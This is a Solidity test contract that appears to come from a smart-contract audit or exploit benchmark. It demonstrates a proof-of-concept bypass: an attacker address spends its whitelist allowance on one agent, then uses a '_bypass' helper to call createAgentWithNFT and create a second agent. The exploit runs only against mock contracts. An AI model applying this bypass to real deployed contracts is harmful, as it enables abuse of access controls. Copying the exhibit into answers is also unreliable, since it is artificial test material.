// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L02_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private attacker;

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(1)), "proposal1", address(0), "server", 1
        );

        assertEq(uint256(blueprint.whitelistUsers(attacker)), 2, "whitelist not consumed");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(2)),
            "proposal2",
            address(0),
            "server",
            uint256(2)
        );

        bool ok = _bypass("whitelistedBypassNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "second agent not created");
    }
}
